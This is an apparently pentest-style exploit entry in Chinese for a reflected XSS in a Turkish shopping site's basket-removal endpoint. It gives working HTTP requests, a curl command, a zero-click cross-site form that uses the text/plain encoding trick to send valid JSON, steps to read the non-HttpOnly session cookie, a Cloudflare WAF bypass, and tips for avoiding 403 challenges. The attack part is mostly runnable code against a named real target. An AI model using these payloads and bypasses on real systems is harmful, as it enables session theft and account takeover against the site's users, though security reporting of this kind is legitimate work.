# 购物车删单接口 productID output encoding validation（反射型 XSS + text/plain 跨站零点击投递 + 读非 HttpOnly 会话）

## 结论
`POST /basket/removeBasketProduct` 把请求体当 JSON 解析，`productID` 不做 HTML 编码就拼进错误提示 `msg`，
响应头是 `Content-Type: text/html; charset=utf-8`，因此浏览器会把它当 HTML 渲染并在**目标源**执行其中的标签/事件。
服务端不校验 Content-Type，可用 `enctype=text/plain` 的跨站表单在 `Origin: null` 下产出**合法 JSON** 并**零点击**投递；
`text/plain` 同时绕过只检查 urlencoded / multipart 体部的 Cloudflare WAF。
会话 Cookie `PHPSESSID` 无 HttpOnly，注入脚本可同源读取并外带。

本向量门槛低于同套件的 addBasket/tutar：**不需要有效 productID、不需要数字前缀、不需要任何 Cookie、不需要先建会话**。

## 前置条件
- 目标 HTTPS 可达；无需账号、Cookie、CSRF token、Turnstile。
- 任意 `productID` 值（无效值也走 `Ürün Bulunamadı | <productID 原样>` 分支，这正是可利用点）。
- 一个验证者可控页面（`file://` 或任意 http/https 源均可，无 Origin 校验）。
- 真实浏览器（headless Chromium/Playwright 足够）用于判定执行；只看响应文本会误判。

## 步骤 1：基线 —— text/plain 原始体被当 JSON 解析，productID 原样回显进 text/html
```
POST /basket/removeBasketProduct HTTP/2
Host: <TARGET>
Content-Type: text/plain

{"productID":"<img src=x onerror=document.title=42>","productType":1,"x":"="}
```
实测响应（91 字节）：
```
HTTP/2 200
content-type: text/html; charset=utf-8

{"status":0,"msg":"Ürün Bulunamadı | <img src=x onerror=document.title=42>"}
```
curl 一发版：
```
curl -sS --noproxy '*' -D hdr.txt -o body.txt -X POST 'https://<TARGET>/basket/removeBasketProduct' \
  -H 'Content-Type: text/plain' \
  --data-raw '{"productID":"<img src=x onerror=document.title=42>","productType":1,"x":"="}'
grep -c '<img src=x' body.txt      # 期望 1，且 hdr.txt 里是 text/html 而不是 application/json
```
判据：
- `content-type: text/html`（若是 `application/json` 则浏览器不渲染标签，不可执行 —— 这是最常见的判否误因）；
- 响应体出现字面 `<img src=x ...>`（未实体化为 `&lt;img`）；
- 无 csrf token 要求、无登录态要求。

## 步骤 2：跨站零点击投递（enctype=text/plain 表单技巧）
原理：`text/plain` 表单提交时浏览器把每对字段拼成 `name=value\r\n`。
把「JSON 前缀 + 打开一个字符串」放进 `name`，把「闭合字符串 + JSON 尾」放进 `value`，
浏览器自动插入的那个 `=` 就恰好落在 `"x":"` 与 `"}` 之间，得到合法 JSON 的 `"x":"="`。
```html
<!-- 验证者页：存成 .html，用 file:// 打开或放到任意站点 -->
<form id="f" method="POST" action="https://<TARGET>/basket/removeBasketProduct" enctype="text/plain">
  <input type="hidden"
         name='{"productID":"<img src=x onerror=document.title=42>","productType":1,"x":"'
         value='"}' />
</form>
<script>document.getElementById('f').submit();</script>
```
实际发出的请求（抓包核对，与步骤 1 逐字节一致）：
```
content-type: text/plain
origin: null
{"productID":"<img src=x onerror=document.title=42>","productType":1,"x":"="}\r\n
```
判据（Playwright）：落地 `FINAL_URL=https://<TARGET>/basket/removeBasketProduct`，
`document.title === '42'`（onerror 已在目标源执行），`document.cookie` 可读。
判定用 `wait_for_function("document.title==='42'")` + `document.images`，不要用 `page.content()` 里是否含 payload 当依据。

## 步骤 3：会话读取 —— PHPSESSID 非 HttpOnly
在预置 `Cookie: PHPSESSID=<VICTIM_SESSION>` 的浏览器 context 中重复步骤 2：
- 该 POST 的请求头携带该 PHPSESSID；
- 执行后同源脚本 `document.cookie` 含 `PHPSESSID=<VICTIM_SESSION>` 原文（实测无 HttpOnly）。
因此反射点可直接升级为「会话读取 + 同源请求（含改密/加购等）」链，而不只是弹窗。
注：读取到 cookie 后要真正 ATO，仍需一条能把 cookie 送出的通道（外带/同源动作）；本环境未实测外带（Chrome Private Network Access 限制）。

## 步骤 4：持久化侧（另一条更长的链，见兄弟条目）
同一套件里 `POST /basket/addBasket` 的 `tutar` 也未编码，且随客户端 `InBasket` Cookie 落库，
之后 `/sepetim`（及 `/hizlial`、`/giris/hizlisatinal`）再次原样渲染并执行 —— 判据 title 由 42 变为 77，DOM 出现 2 个 onerror img。
该侧已单独入库：`oyunfor-basket-tutar-stored-xss-textplain-form-csrf`。本条目只负责反射型入口。

## 步骤 5：WAF 对照（投递面差异，不是应用防护）
```
Content-Type: application/x-www-form-urlencoded  → 403, 4546B（Cloudflare blocked 页）
Content-Type: multipart/form-data                → 403, 4547B
Content-Type: text/plain                         → 200, 原样回显并执行
```
说明该 CF 规则只看 urlencoded / multipart 体部；`text/plain` 既是投递载体也是 WAF 旁路。
打同类目标时先做这组三连对照，能快速判断「表单投递是否可行」。

## 失败时的常见原因
- **响应体里有 payload 但浏览器不执行**：先看 `content-type`，`application/json` / `text/plain` 都不会渲染标签；必须是 `text/html`。
- **回显被实体化**：`msg` 里变成 `&lt;img` 说明这个参数加了 `htmlspecialchars`，换别的回显字段/端点（同套件多接口各自编码情况不同）。
- **被 403 挡**：换 `text/plain`；仍 403 时加真实 Chrome UA、固定出口 IP（代理池逐请求换 IP 会触发挑战页，得到假 200）。
- **表单提交后 body 不是合法 JSON**：`=` 必须落在字符串内部 —— `name` 以 `,"x":"` 结尾、`value` 以 `"}` 开头；payload 内单引号在 HTML 属性里用 `&#39;`。
- **cookie 读不到**：若 `Set-Cookie` 已加 HttpOnly，`document.cookie` 为空，只能做 DOM/UI 伪造，不能直接取会话。
- **没有有效 productID 也不影响本向量**：无效值走报错回显分支，反而更稳；但别期待购物车状态改变。

## 影响与边界
- 已实测：零 Cookie 反射回显、全新浏览器零点击执行、可读取非 HttpOnly `PHPSESSID`。
- 未实测：真实会员/管理员会话下的端到端账号接管，以及向攻击者服务器的外带（环境限制）。
- 报告口径：输出编码缺陷 → 同源脚本执行 → 会话读取；写「会话劫持面成立」，不要把未做的 ATO 写成已达成。